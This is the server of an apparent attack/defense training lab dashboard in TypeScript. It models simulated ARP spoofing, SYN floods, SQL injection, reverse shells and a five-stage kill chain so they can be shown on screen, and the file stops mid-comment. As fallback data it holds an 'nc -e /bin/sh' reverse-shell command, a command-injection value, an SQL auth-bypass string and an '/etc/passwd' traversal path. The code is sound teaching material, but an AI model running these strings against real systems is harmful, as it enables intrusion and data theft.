import express, { Request, Response } from 'express';
import http from 'http';
import { Server as SocketIOServer } from 'socket.io';
import cors from 'cors';
import path from 'path';
import { config, lanConfigManager } from './config';
import { RingBuffer } from './ring-buffer';
import { LanHeartbeatService } from './lan-heartbeat';
import { DetectionRulesEngine } from './detection-rules';
import type { LanConfigPatch } from './lan-config';
import type {
  TelemetryLog,
  ArpCacheEntry,
  SniffedPacket,
  NetworkAttackState,
  ProcessTreeNode,
  L7SecurityAlert,
  OsAndL7AttackState,
  KillChainStageId,
  KillChainStageStatus,
  KillChainProgressState,
  LabResetSummary,
  CapturedPacketEvent,
  DetectionRuleHitEvent,
  IpBlockEnforcementLayer,
} from '@shared/schemas';
import type { AttackEvent } from '@shared/schemas/attack-event';
import { readFileSync } from 'node:fs';
import Ajv from 'ajv';
import { TargetDefense, isDefenseSubFlag, isDefenseLayerId } from './defense';

const app = express();
const server = http.createServer(app);

// Cấu hình Socket.io với CORS linh hoạt
const io = new SocketIOServer(server, {
  cors: {
    origin: '*',
    methods: ['GET', 'POST'],
  },
});

// Middleware
app.use(cors());
app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true }));

// Khởi tạo Ring Buffer tối đa 300 phần tử trong RAM
const telemetryBuffer = new RingBuffer<TelemetryLog>(config.maxBufferSize);

// Trạng thái hệ thống và sockets thời gian thực
const initialLanEndpoints = lanConfigManager.getConfig().endpoints;
const defense = new TargetDefense(initialLanEndpoints.target_app_url, {
  targetAgentUrl: initialLanEndpoints.target_agent_url,
  attackerUrl: initialLanEndpoints.attacker_url,
  whitelistIps: initialLanEndpoints.whitelist_ips,
});
const detectionEngine = new DetectionRulesEngine({ maxPackets: 300, maxHits: 200 });

function broadcastAutoMitigation() {
  io.emit('AUTO_MITIGATION_UPDATE', {
    auto_mitigation: defense.getAutoMitigationState(),
  });
}

async function processRuleHitsWithAutoMitigation(hits: DetectionRuleHitEvent[]) {
  if (!hits.length || isResettingLab) return;
  let anyTriggered = false;
  let shieldChanged = false;
  for (const hit of hits) {
    const prevMitigation = hit.mitigation_applied;
    const rule = detectionEngine.getRule(hit.rule_id);
    const outcome = await defense.handleRuleHitAutoMitigation(hit, rule);
    if (outcome.triggered) {
      anyTriggered = true;
      detectionEngine.markHitMitigated(hit, prevMitigation);
      if (outcome.shield_enabled === 'l1' || outcome.shield_enabled === 'l2') {
        applyLayerSideEffects(outcome.shield_enabled, true);
        shieldChanged = true;
      } else if (outcome.shield_enabled === 'l3') {
        shieldChanged = true;
      }
    }
  }
  if (isResettingLab) return;
  io.emit('RULE_HIT_UPDATE', {
    hits,
    rule_stats: detectionEngine.getRuleStats(),
  });
  if (shieldChanged) {
    broadcastDefense();
  }
  if (anyTriggered) {
    broadcastAutoMitigation();
  }
}
const lanHeartbeat = new LanHeartbeatService(
  lanConfigManager,
  () => io.engine.clientsCount,
  (snapshot) => {
    io.emit('LAN_HEARTBEAT_UPDATE', snapshot);
  },
);
const attackEvents = new Map<string, AttackEvent>();
const validateAttack = new Ajv({ strict: false }).compile<AttackEvent>(JSON.parse(readFileSync(config.attackSchema, 'utf8')));
const socketMetrics = {
  source: 'simulated' as 'simulated' | 'host_agent',
  established: 12,
  syn_recv: 0,
  time_wait: 4,
  last_updated: new Date().toISOString(),
};

// ==========================================
// W3-T1: L2/L4 NETWORK ATTACK STATE (ARP, MITM, SYN, RST)
// ==========================================
const DEFAULT_MACS = {
  client: '02:42:ac:14:00:0a',
  target: '02:42:ac:14:00:14',
  attacker: '02:42:ac:14:00:42',
};

function createCleanArpTable(): ArpCacheEntry[] {
  const now = new Date().toISOString();
  return [
    {
      ip: config.nodes.client,
      mac: DEFAULT_MACS.client,
      expected_mac: DEFAULT_MACS.client,
      iface: 'eth0',
      role: 'CLIENT',
      spoofed: false,
      updated_at: now,
    },
    {
      ip: config.nodes.target,
      mac: DEFAULT_MACS.target,
      expected_mac: DEFAULT_MACS.target,
      iface: 'eth0',
      role: 'TARGET_SERVER',
      spoofed: false,
      updated_at: now,
    },
    {
      ip: config.nodes.attacker,
      mac: DEFAULT_MACS.attacker,
      expected_mac: DEFAULT_MACS.attacker,
      iface: 'eth0',
      role: 'HACKER',
      spoofed: false,
      updated_at: now,
    },
  ];
}

const SYN_HISTORY_LENGTH = 16;

const networkState: NetworkAttackState = {
  mitm_active: false,
  arp_table: createCleanArpTable(),
  sniffed_packets: [],
  rst_injection: {
    active: false,
    disrupted_sessions: 0,
    last_rst_at: null,
    last_seq_num: null,
    victim_ip: config.nodes.client,
    target_ip: config.nodes.target,
  },
  syn_history: Array(SYN_HISTORY_LENGTH).fill(0),
  last_updated: new Date().toISOString(),
};

function recordSynHistory(value: number) {
  networkState.syn_history.push(value);
  if (networkState.syn_history.length > SYN_HISTORY_LENGTH) {
    networkState.syn_history.shift();
  }
  networkState.last_updated = new Date().toISOString();
}

function poisonArpCache(hackerMac: string = DEFAULT_MACS.attacker) {
  const now = new Date().toISOString();
  networkState.mitm_active = true;
  networkState.arp_table = networkState.arp_table.map((entry) => {
    if (entry.role === 'TARGET_SERVER' || entry.role === 'CLIENT') {
      return {
        ...entry,
        mac: hackerMac,
        spoofed: true,
        updated_at: now,
      };
    }
    return { ...entry, updated_at: now };
  });
  networkState.last_updated = now;
}

function resetNetworkState() {
  networkState.mitm_active = false;
  networkState.arp_table = createCleanArpTable();
  networkState.sniffed_packets = [];
  networkState.rst_injection = {
    active: false,
    disrupted_sessions: 0,
    last_rst_at: null,
    last_seq_num: null,
    victim_ip: config.nodes.client,
    target_ip: config.nodes.target,
  };
  networkState.syn_history = Array(SYN_HISTORY_LENGTH).fill(0);
  networkState.last_updated = new Date().toISOString();
}

// ==========================================
// W4-T1: OS & L7 ATTACK STATE (PSTREE, REVERSE SHELL, LSOF FD GAUGE, SQLI/BRUTE-FORCE ALERTS)
// ==========================================
function createCleanProcessTree(): ProcessTreeNode[] {
  return [
    {
      pid: 1,
      name: 'python3',
      cmd: 'python3 /app/target-entrypoint.py',
      user: 'root',
      suspicious: false,
      children: [
        {
          pid: 18,
          name: 'sshd',
          cmd: '/usr/sbin/sshd -D -e',
          user: 'root',
          suspicious: false,
          children: [],
        },
        {
          pid: 24,
          name: 'node',
          cmd: 'node dist/main.js (Target Server :8000)',
          user: 'node',
          suspicious: false,
          children: [
            {
              pid: 31,
              name: 'sqlite3-worker',
              cmd: 'sqlite3 /data/target.sqlite',
              user: 'node',
              suspicious: false,
            },
          ],
        },
      ],
    },
  ];
}

function createCleanOsL7State(): OsAndL7AttackState {
  return {
    pstree: createCleanProcessTree(),
    suspicious_processes: [],
    reverse_shell: {
      active: false,
      spawned_at: null,
      shell_cmd: null,
      server_ip: config.nodes.target,
      hacker_ip: config.nodes.attacker,
      hacker_port: 4444,
      pid: null,
    },
    fd_metrics: {
      open_fds: 42,
      max_fds: 1024,
      peak_fds: 42,
      status: 'NORMAL',
      suspicious_files: [],
      process_count: 4,
    },
    l7_alerts: [],
    l7_counters: {
      sqli_count: 0,
      brute_force_count: 0,
      cmd_injection_count: 0,
      path_traversal_count: 0,
      heavy_dos_count: 0,
    },
    last_updated: new Date().toISOString(),
  };
}

let osL7State: OsAndL7AttackState = createCleanOsL7State();
let bruteForceAttemptsTracker = 0;

function resetOsL7State() {
  osL7State = createCleanOsL7State();
  bruteForceAttemptsTracker = 0;
}

// ==========================================
// W6-ALL & W6-T1: KILL CHAIN 5-STAGE LIVE ORCHESTRATION STATE
// ==========================================
function createCleanKillChainState(): KillChainProgressState {
  const now = new Date().toISOString();
  return {
    active: false,
    current_stage: null,
    stages: [
      {
        stage: 1,
        code: 'RECON_MITM',
        title: '① Recon & ARP MitM',
        layer: 'L2_NETWORK',
        state: 'IDLE',
        blocked_by: null,
        summary: 'ARP Cache Poisoning & HTTP Credential Sniffing (TV2)',
        executed_at: null,
      },
      {
        stage: 2,
        code: 'L7_AUTH_BYPASS',
        title: '② L7 SQLi & Brute-Force',
        layer: 'L7_APP',
        state: 'IDLE',
        blocked_by: null,
        summary: 'Low-rate 1 req/s Firewall Bypass & SQLi Admin Login (TV3)',
        executed_at: null,
      },
      {
        stage: 3,
        code: 'OS_REVERSE_SHELL',
        title: '③ OS Reverse Shell',
        layer: 'OS_KERNEL',
        state: 'IDLE',
        blocked_by: null,
        summary: 'Command Injection -> /bin/sh -> nc Reverse Shell :4444 (TV2+TV3)',
        executed_at: null,
      },
      {
        stage: 4,
        code: 'DATA_EXFILTRATION',
        title: '④ Data Exfiltration',
        layer: 'L7_APP',
        state: 'IDLE',
        blocked_by: null,
        summary: 'Path Traversal (/etc/passwd) & Confidential Blueprint Leak (TV2+TV3)',
        executed_at: null,
      },
      {
        stage: 5,
        code: 'SYN_FD_IMPACT',
        title: '⑤ SYN Flood & FD/RST Impact',
        layer: 'L4_OS_IMPACT',
        state: 'IDLE',
        blocked_by: null,
        summary: 'TCP SYN Flood Backlog Overflow + lsof FD Exhaustion + TCP RST (TV2)',
        executed_at: null,
      },
    ],
    last_updated: now,
  };
}

let killChainState: KillChainProgressState = createCleanKillChainState();

function resetKillChainState() {
  killChainState = createCleanKillChainState();
}

function updateKillChainStageFromTag(tag: string, blocked: boolean, blockedByLabel: string | null, customSummary?: string) {
  let stageNum: KillChainStageId | null = null;
  if (tag === 'ARP_SPOOF') stageNum = 1;
  else if (tag === 'SQL_INJECTION' || tag === 'BRUTE_FORCE') stageNum = 2;
  else if (tag === 'COMMAND_INJECTION' || tag === 'REVERSE_SHELL') stageNum = 3;
  else if (tag === 'PATH_TRAVERSAL') stageNum = 4;
  else if (tag === 'SYN_FLOOD' || tag === 'FD_EXHAUSTION' || tag === 'RST_INJECTION') stageNum = 5;

  if (!stageNum) return;

  const now = new Date().toISOString();
  killChainState.active = true;
  killChainState.current_stage = stageNum;
  killChainState.last_updated = now;
  const item = killChainState.stages.find((s) => s.stage === stageNum);
  if (item) {
    item.state = blocked ? 'BLOCKED' : 'COMPROMISED';
    item.blocked_by = blocked ? blockedByLabel : null;
    if (customSummary) item.summary = customSummary;
    item.executed_at = now;
  }
}

function computeFdStatus(openFds: number, maxFds: number): 'NORMAL' | 'WARNING' | 'EXHAUSTED' {
  const ratio = maxFds > 0 ? openFds / maxFds : 0;
  if (ratio >= 0.85) return 'EXHAUSTED';
  if (ratio >= 0.55) return 'WARNING';
  return 'NORMAL';
}

function updateFdMetrics(openFds: number, maxFds?: number, extraFile?: string) {
  if (typeof maxFds === 'number' && maxFds > 0) {
    osL7State.fd_metrics.max_fds = maxFds;
  }
  const clamped = Math.max(12, Math.min(osL7State.fd_metrics.max_fds, Math.round(openFds)));
  osL7State.fd_metrics.open_fds = clamped;
  if (clamped > osL7State.fd_metrics.peak_fds) {
    osL7State.fd_metrics.peak_fds = clamped;
  }
  osL7State.fd_metrics.status = computeFdStatus(clamped, osL7State.fd_metrics.max_fds);
  if (extraFile && !osL7State.fd_metrics.suspicious_files.includes(extraFile)) {
    osL7State.fd_metrics.suspicious_files.push(extraFile);
    if (osL7State.fd_metrics.suspicious_files.length > 8) {
      osL7State.fd_metrics.suspicious_files.shift();
    }
  }
  osL7State.last_updated = new Date().toISOString();
}

function countTreeProcesses(nodes: ProcessTreeNode[]): number {
  let count = 0;
  for (const n of nodes) {
    count += 1;
    if (Array.isArray(n.children)) {
      count += countTreeProcesses(n.children);
    }
  }
  return count;
}

function spawnReverseShellInTree(shellCmd?: string, hackerPort = 4444) {
  const now = new Date().toISOString();
  const cmdStr = shellCmd || `nc -e /bin/sh ${config.nodes.attacker} ${hackerPort}`;
  const shPid = 412;
  const ncPid = 413;

  const cleanTree = createCleanProcessTree();
  const rootNode = cleanTree[0];
  const nodeServerProc = rootNode?.children?.find((c) => c.name === 'node');
  if (nodeServerProc) {
    nodeServerProc.children = [
      ...(nodeServerProc.children || []),
      {
        pid: shPid,
        name: '/bin/sh',
        cmd: `/bin/sh -c "ping -c 1 127.0.0.1; ${cmdStr}"`,
        user: 'node',
        suspicious: true,
        children: [
          {
            pid: ncPid,
            name: 'nc',
            cmd: cmdStr,
            user: 'node',
            suspicious: true,
            children: [
              {
                pid: 414,
                name: '/bin/sh',
                cmd: '/bin/sh -i (interactive reverse shell)',
                user: 'node',
                suspicious: true,
              },
            ],
          },
        ],
      },
    ];
  }

  osL7State.pstree = cleanTree;
  osL7State.suspicious_processes = ['/bin/sh -c', cmdStr, '/bin/sh -i'];
  osL7State.reverse_shell = {
    active: true,
    spawned_at: now,
    shell_cmd: cmdStr,
    server_ip: config.nodes.target,
    hacker_ip: config.nodes.attacker,
    hacker_port: hackerPort,
    pid: ncPid,
  };
  osL7State.fd_metrics.process_count = countTreeProcesses(osL7State.pstree);
  updateFdMetrics(
    Math.max(osL7State.fd_metrics.open_fds + 18, 76),
    undefined,
    `socket:[reverse-shell -> ${config.nodes.attacker}:${hackerPort}]`,
  );
  osL7State.last_updated = now;
}

function appendL7Alert(alert: Omit<L7SecurityAlert, 'id' | 'timestamp'> & { id?: string; timestamp?: string }) {
  const entry: L7SecurityAlert = {
    id: alert.id || `l7-${Date.now()}-${Math.random().toString(36).slice(2, 7)}`,
    timestamp: alert.timestamp || new Date().toISOString(),
    category: alert.category,
    severity: alert.severity,
    client_ip: alert.client_ip,
    endpoint: alert.endpoint,
    payload_preview: alert.payload_preview,
    status_code: alert.status_code,
    blocked: alert.blocked,
    attempts_count: alert.attempts_count,
    rate_rps: alert.rate_rps,
  };
  osL7State.l7_alerts.push(entry);
  if (osL7State.l7_alerts.length > 50) {
    osL7State.l7_alerts.shift();
  }
  osL7State.last_updated = entry.timestamp;
  return entry;
}

function updateOsAndL7FromLog(log: TelemetryLog) {
  const tag = log.attack_tag || 'NORMAL';
  const summary = typeof log.payload_summary === 'object' && log.payload_summary !== null
    ? (log.payload_summary as Record<string, unknown>)
    : {};
  const body = typeof summary.body_preview === 'object' && summary.body_preview !== null
    ? (summary.body_preview as Record<string, unknown>)
    : {};
  const query = typeof summary.query === 'object' && summary.query !== null
    ? (summary.query as Record<string, unknown>)
    : {};
  const isBlocked =
    log.defense_action === 'blocked' ||
    log.defense_action === 'sanitized' ||
    log.defense_action === 'rate_limited' ||
    log.status_code === 400 ||
    log.status_code === 401 ||
    log.status_code === 403 ||
    log.status_code === 429;
  const ts = typeof log.timestamp === 'string' ? log.timestamp : new Date().toISOString();

  if (tag === 'SQL_INJECTION') {
    osL7State.l7_counters.sqli_count += 1;
    const rawUser = typeof body.username === 'string' ? body.username : "admin' OR '1'='1' --";
    appendL7Alert({
      timestamp: ts,
      category: 'SQL_INJECTION',
      severity: 'CRITICAL',
      client_ip: log.client_ip,
      endpoint: log.endpoint,
      payload_preview: `username="${rawUser}" (SQL Auth Bypass)`,
      status_code: log.status_code,
      blocked: isBlocked && log.status_code !== 200,
    });
  } else if (
    tag === 'BRUTE_FORCE' ||
    (log.endpoint.includes('login') && (log.status_code === 401 || log.status_code === 429) && tag !== 'SQL_INJECTION')
  ) {
    osL7State.l7_counters.brute_force_count += 1;
    const attempts = typeof summary.attempts_count === 'number'
      ? summary.attempts_count
      : (bruteForceAttemptsTracker += 1);
    const rateRps = typeof summary.rate_rps === 'number' ? summary.rate_rps : 1;
    const userTarget = typeof body.username === 'string' ? body.username : 'admin';
    const passGuess = typeof body.password === 'string' ? body.password : ` wordlist#${attempts}`;
    appendL7Alert({
      timestamp: ts,
      category: 'BRUTE_FORCE',
      severity: attempts >= 5 ? 'CRITICAL' : 'HIGH',
      client_ip: log.client_ip,
      endpoint: log.endpoint,
      payload_preview: `user="${userTarget}" pass="${passGuess}" (${attempts} attempts @ ${rateRps} req/s)`,
      status_code: log.status_code,
      blocked: log.status_code === 429 || log.defense_action === 'rate_limited',
      attempts_count: attempts,
      rate_rps: rateRps,
    });
  } else if (tag === 'COMMAND_INJECTION' || tag === 'REVERSE_SHELL') {
    osL7State.l7_counters.cmd_injection_count += 1;
    const hostParam = typeof query.host === 'string'
      ? query.host
      : typeof summary.shell_cmd === 'string'
        ? summary.shell_cmd
        : `127.0.0.1; nc -e /bin/sh ${config.nodes.attacker} 4444`;
    const blockedByL3 = (log.status_code >= 400 || log.defense_action === 'blocked' || log.defense_action === 'sanitized') && tag !== 'REVERSE_SHELL';
    const blockedByL2 = defense.l2Os;
    const blocked = blockedByL3 || blockedByL2;
    appendL7Alert({
      timestamp: ts,
      category: 'COMMAND_INJECTION',
      severity: 'CRITICAL',
      client_ip: log.client_ip,
      endpoint: log.endpoint,
      payload_preview: blockedByL2 && !blockedByL3
        ? `cmd="${hostParam}" [BLOCKED BY L2 OS: nologin/cgroups]`
        : `cmd="${hostParam}"`,
      status_code: blockedByL2 && log.status_code < 400 ? 403 : log.status_code,
      blocked,
    });
    if (!blocked) {
      const shellCmd = typeof summary.shell_cmd === 'string'
        ? summary.shell_cmd
        : `nc -e /bin/sh ${config.nodes.attacker} 4444`;
      spawnReverseShellInTree(shellCmd);
    }
  } else if (tag === 'PATH_TRAVERSAL') {
    osL7State.l7_counters.path_traversal_count += 1;
    const targetFile = typeof query.name === 'string'
      ? query.name
      : typeof query.file === 'string'
        ? query.file
        : typeof summary.target_file === 'string'
          ? summary.target_file
          : '../../../../etc/passwd';
    const blocked = log.status_code >= 400 || log.defense_action === 'blocked' || log.defense_action === 'sanitized';
    appendL7Alert({
      timestamp: ts,
      category: 'PATH_TRAVERSAL',
      severity: 'HIGH',
      client_ip: log.client_ip,
      endpoint: log.endpoint,
      payload_preview: `file="${targetFile}"`,
      status_code: log.status_code,
      blocked,
    });
    if (!blocked) {
      updateFdMetrics(osL7State.fd_metrics.open_fds + 6, undefined, targetFile.includes('environ') ? '/proc/self/environ' : '/etc/passwd');
    }
  } else if (tag === 'FD_EXHAUSTION' || tag === 'FORK_BOMB') {
    if (defense.l2Os) {
      // L2 OS Shield (ulimit -n 512 / cgroups pids.max=50) contains FD exhaustion and fork bomb!
      updateFdMetrics(Math.min(180, osL7State.fd_metrics.open_fds + 24), 512);
      osL7State.fd_metrics.process_count = Math.min(12, osL7State.fd_metrics.process_count);
    } else {
      const requestedFds = typeof summary.open_fds === 'number' ? summary.open_fds : 960;
      const maxFds = typeof summary.max_fds === 'number' ? summary.max_fds : osL7State.fd_metrics.max_fds;
      updateFdMetrics(requestedFds, maxFds, '/tmp/fd_exhaust_hold_* (x900)');
      osL7State.fd_metrics.process_count = tag === 'FORK_BOMB' ? 128 : Math.max(8, osL7State.fd_metrics.process_count);
    }
  } else if (tag === 'HEAVY_DOS') {
    osL7State.l7_counters.heavy_dos_count += 1;
    const iter = typeof query.iterations === 'number' ? query.iterations : 500000;
    const blocked = log.status_code === 429 || log.defense_action === 'rate_limited';
    appendL7Alert({
      timestamp: ts,
      category: 'HEAVY_DOS',
      severity: 'HIGH',
      client_ip: log.client_ip,
      endpoint: log.endpoint,
      payload_preview: `Heavy Report CPU Exhaustion (iterations=${iter})`,
      status_code: log.status_code,
      blocked,
    });
    if (!blocked) {
      updateFdMetrics(Math.min(osL7State.fd_metrics.max_fds, osL7State.fd_metrics.open_fds + 45));
    }
  }
}

function appendSniffedPacket(packet: Omit<SniffedPacket, 'id' | 'timestamp'> & { id?: string; timestamp?: string }) {
  const entry: SniffedPacket = {
    id: packet.id || `sniff-${Date.now()}-${Math.random().toString(36).slice(2, 7)}`,
    timestamp: packet.timestamp || new Date().toISOString(),
    src_ip: packet.src_ip,
    dst_ip: packet.dst_ip,
    method: packet.method,
    endpoint: packet.endpoint,
    username: packet.username,
    password: packet.password,
    token_preview: packet.token_preview,
    raw_preview: packet.raw_preview,
  };
  networkState.sniffed_packets.push(entry);
  if (networkState.sniffed_packets.length > 50) {
    networkState.sniffed_packets.shift();
  }
  networkState.last_updated = entry.timestamp;
  return entry;
}

function extractSniffedInfoFromLog(log: TelemetryLog) {
  const summary = typeof log.payload_summary === 'object' && log.payload_summary !== null
    ? (log.payload_summary as Record<string, unknown>)
    : {};
  const body = typeof summary.body_preview === 'object' && summary.body_preview !== null
    ? (summary.body_preview as Record<string, unknown>)
    : {};
  const headers = typeof summary.headers === 'object' && summary.headers !== null
    ? (summary.headers as Record<string, string>)
    : {};

  const username = typeof body.username === 'string'
    ? body.username
    : typeof summary.username === 'string'
      ? summary.username
      : undefined;
  const password = typeof body.password === 'string'
    ? body.password
    : typeof summary.password === 'string'
      ? summary.password
      : undefined;
  const tokenPreview = typeof body.token === 'string'
    ? body.token
    : typeof summary.token_preview === 'string'
      ? summary.token_preview
      : typeof headers.authorization === 'string'
        ? headers.authorization
        : undefined;

  const isAuthEndpoint = log.endpoint.includes('login') || log.endpoint.includes('auth');
  if (username || password || tokenPreview || isAuthEndpoint || log.attack_tag === 'ARP_SPOOF') {
    const userVal = username || 'engineer_user';
    const passVal = password || 'pass123';
    const tokVal = tokenPreview || 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJlbmdpbmVlcl91c2VyIn0...';
    appendSniffedPacket({
      timestamp: typeof log.timestamp === 'string' ? log.timestamp : new Date().toISOString(),
      src_ip: config.nodes.client,
      dst_ip: config.nodes.target,
      method: log.method,
      endpoint: log.endpoint,
      username: userVal,
      password: passVal,
      token_preview: tokVal,
      raw_preview: `${log.method} ${log.endpoint} HTTP/1.1 | user="${userVal}" pass="${passVal}" | Auth: ${tokVal.slice(0, 36)}...`,
    });
  }
}

/**
 * Cập nhật động các chỉ số kết nối TCP & trạng thái L2/L4 dựa trên bản tin Telemetry nhận được
 */
function updateTcpMetrics(log: TelemetryLog) {
  const isAttack = Boolean(log.is_suspicious || (log.attack_tag && log.attack_tag !== 'NORMAL'));

  if (log.attack_tag === 'SYN_FLOOD') {
    if (defense.l1Network) {
      // L1 Network Shield (iptables SYN_FLOOD_LIMIT) drops SYN flood packets at L4 perimeter
      socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 2, 18);
    } else if (defense.l2Os) {
      // L2 OS Shield (net.ipv4.tcp_syncookies=1) prevents half-open backlog saturation
      socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 6, 32);
    } else {
      socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 25, 250);
    }
  } else if (log.attack_tag === 'ARP_SPOOF') {
    if (!defense.l1Network) {
      poisonArpCache();
      extractSniffedInfoFromLog(log);
    }
  } else if (log.attack_tag === 'RST_INJECTION') {
    if (!defense.l1Network) {
      const summary = typeof log.payload_summary === 'object' && log.payload_summary !== null
        ? (log.payload_summary as Record<string, unknown>)
        : {};
      const seqNum = typeof summary.seq_num === 'number'
        ? summary.seq_num
        : Math.floor(100000000 + Math.random() * 900000000);
      networkState.rst_injection = {
        active: true,
        disrupted_sessions: networkState.rst_injection.disrupted_sessions + 1,
        last_rst_at: new Date().toISOString(),
        last_seq_num: seqNum,
        victim_ip: config.nodes.client,
        target_ip: config.nodes.target,
      };
      socketMetrics.established = Math.max(1, socketMetrics.established - 4);
      socketMetrics.time_wait = Math.min(socketMetrics.time_wait + 3, 40);
    }
  } else if (log.attack_tag === 'HEAVY_DOS') {
    socketMetrics.established = Math.min(socketMetrics.established + 8, 120);
    socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 5, 80);
  } else if (isAttack) {
    socketMetrics.syn_recv = Math.min(socketMetrics.syn_recv + 2, 40);
  } else {
    // Lưu lượng bình thường
    socketMetrics.established = Math.max(8, Math.min(socketMetrics.established + 1, 60));
    socketMetrics.time_wait = Math.min(socketMetrics.time_wait + 1, 30);
    // Nếu đang bị MitM ARP Spoofing (và Khiên L1 tắt), mọi request từ Client đều đi qua Hacker và bị Sniff!
    if (networkState.mitm_active && !defense.l1Network) {
      extractSniffedInfoFromLog(log);
    }
  }

  recordSynHistory(socketMetrics.syn_recv);
  socketMetrics.last_updated = new Date().toISOString();
}

let isResettingLab = false;

// Giảm dần các kết nối SYN_RECV theo chu kỳ nếu không có bão gói tin tiếp diễn (chỉ áp dụng ở chế độ simulated)
const synDecayInterval = setInterval(() => {
  if (isResettingLab || socketMetrics.source === 'host_agent') return;
  let changed = false;
  if (socketMetrics.syn_recv > 0) {
    socketMetrics.syn_recv = Math.max(0, socketMetrics.syn_recv - 4);
    recordSynHistory(socketMetrics.syn_recv);
    changed = true;
  }
  if (socketMetrics.time_wait > 4) {
    socketMetrics.time_wait = Math.max(4, socketMetrics.time_wait - 1);
    changed = true;
  }
  if (socketMetrics.established > 12) {
    socketMetrics.established = Math.max(12, socketMetrics.established - 1);
    changed = true;
  }
  if (changed) {
    socketMetrics.last_updated = new Date().toISOString();
    io.emit('NETWORK_STATE_UPDATE', {
      network_state: networkState,
      metrics: socketMetrics,
    });
  }
}, 1500);
synDecayInterval.unref();
server.on('close', () => clearInterval(synDecayInterval));

// ==========================================
// REST API ENDPOINTS
// ==========================================

/**
 * POST /api/telemetry
 * Điểm tiếp nhận bản tin TelemetryLog từ Target App, Client hoặc Attacker
 */
app.post('/api/telemetry', (req: Request, res: Response) => {
  const log: TelemetryLog = req.body;

  if (!log || !log.endpoint || typeof log.status_code !== 'number') {
    res.status(400).json({
      success: false,
      message: 'Bản tin Telemetry không đúng định dạng TelemetryLog.',
    });
    return;
  }

  // Chuẩn hóa timestamp nếu thiếu
  if (!log.timestamp) {
    log.timestamp = new Date().toISOString();
  }

  // Ghi nhận Máy 1 Target App vừa gửi Telemetry L7 qua LAN
  lanHeartbeat.recordSighting('target_app_l7');

  // 1. Lưu vào Ring Buffer (FIFO, max 300)
  telemetryBuffer.push(log);

  // 2. Cập nhật chỉ số socket & trạng thái OS/L7 (W4-T1)
  updateTcpMetrics(log);
  updateOsAndL7FromLog(log);

  // 2b. W6-ALL: Tự động cập nhật thanh tiến trình Kill Chain dựa trên bản tin Telemetry
  const tag = log.attack_tag || 'NORMAL';
  if (tag !== 'NORMAL') {
    const blockedByL1 = defense.l1Network && (tag === 'ARP_SPOOF' || tag === 'RST_INJECTION' || tag === 'SYN_FLOOD');
    const blockedByL2 =
      defense.l2Os &&
      ((tag === 'SYN_FLOOD' && !defense.l1Network) ||
        tag === 'FD_EXHAUSTION' ||
        tag === 'FORK_BOMB' ||
        ((tag === 'COMMAND_INJECTION' || tag === 'REVERSE_SHELL') && log.status_code < 400));
    const blockedByL3 =
      log.defense_action === 'blocked' ||
      log.defense_action === 'sanitized' ||
      log.defense_action === 'rate_limited' ||
      (log.status_code >= 400 && log.status_code < 500 && tag !== 'RST_INJECTION');
    const isBlocked = Boolean(blockedByL1 || blockedByL2 || blockedByL3);
    const shieldLabel = blockedByL1
      ? 'L1_NETWORK_SHIELD'
      : blockedByL2
        ? 'L2_OS_KERNEL_SHIELD'
        : blockedByL3
          ? 'L3_APP_SHIELD'
          : null;
    updateKillChainStageFromTag(tag, isBlocked, shieldLabel);
  }

  // 2c. F2-T1: Đánh giá Detection Rules Engine (L7) & đẩy vào Live Packet Inspector
  const l7Detection = detectionEngine.evaluateL7Telemetry(log, defense.getLayersState(), {
    target: config.nodes.target,
    attacker: config.nodes.attacker,
  });

  // 2d. Đồng bộ ngược nếu Target App tự động chặn IP (L7 Auto-Block / L7 IP Ban)
  const logMeta =
    log.metadata && typeof log.metadata === 'object'
      ? (log.metadata as Record<string, unknown>)
      : null;
  const targetAutoBlocked = Boolean(logMeta?.l7_auto_blocked || logMeta?.l7_ip_ban);
  if (targetAutoBlocked && log.client_ip) {
    const rawEntry =
      logMeta?.l7_block_entry && typeof logMeta.l7_block_entry === 'object'
        ? (logMeta.l7_block_entry as Record<string, unknown>)
        : null;
    const syncRes = defense.syncBlockedIpFromTarget({
      ip: String(rawEntry?.ip || log.client_ip),
      mode: String(rawEntry?.mode || logMeta?.block_mode || 'AUTO'),
      reason: String(
        rawEntry?.reason ||
          logMeta?.reason ||
          (l7Detection.rule_hit
            ? `Auto-blocked by Target L3 (${l7Detection.rule_hit.rule_id})`
            : 'Auto-blocked by Target Server L3 Application Defense'),
      ),
      rule_id:
        (typeof rawEntry?.rule_id === 'string' && rawEntry.rule_id) ||
        l7Detection.rule_hit?.rule_id ||
        (typeof log.rule_id === 'string' ? log.rule_id : null),
      blocked_at: typeof rawEntry?.blocked_at === 'string' ? rawEntry.blocked_at : undefined,
      expires_at: typeof rawEntry?.expires_at === 'string' ? rawEntry.expires_at : null,
      violation_count:
        typeof rawEntry?.violation_count === 'number'
          ? rawEntry.violation_count
          : typeof logMeta?.l7_violation_count === 'number'
            ? logMeta.l7_violation_count
            : undefined,
    });
    if (syncRes.changed) {
      broadcastAutoMitigation();
    }
  }

  // 3. Phát tán sự kiện thời gian thực qua WebSocket
  io.emit('GOD_VIEW_UPDATE', {
    log,
    buffer_size: telemetryBuffer.size(),
    metrics: socketMetrics,
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
    defense_l3_state: defense.state,
    defense_layers: defense.getLayersState(),
  });
  io.emit('PACKET_CAPTURE_UPDATE', {
    packets: [l7Detection.packet],
    packet_stats: detectionEngine.getPacketStats(),
  });
  if (l7Detection.rule_hit) {
    void processRuleHitsWithAutoMitigation([l7Detection.rule_hit]);
  }

  res.status(200).json({
    success: true,
    message: 'Telemetry logged and broadcasted successfully.',
    buffer_size: telemetryBuffer.size(),
    rule_hit: l7Detection.rule_hit,
  });
});

/**
 * GET /api/telemetry/history
 * Trả về toàn bộ danh sách bản tin hiện có trong bộ đệm khi giao diện tải lại (F5)
 */
app.get('/api/telemetry/history', (req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    count: telemetryBuffer.size(),
    capacity: telemetryBuffer.getCapacity(),
    history: telemetryBuffer.getAll(),
    defense_l3_state: defense.state,
    defense_layers: defense.getLayersState(),
    metrics: socketMetrics,
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
  });
});

/**
 * DELETE /api/telemetry/clear
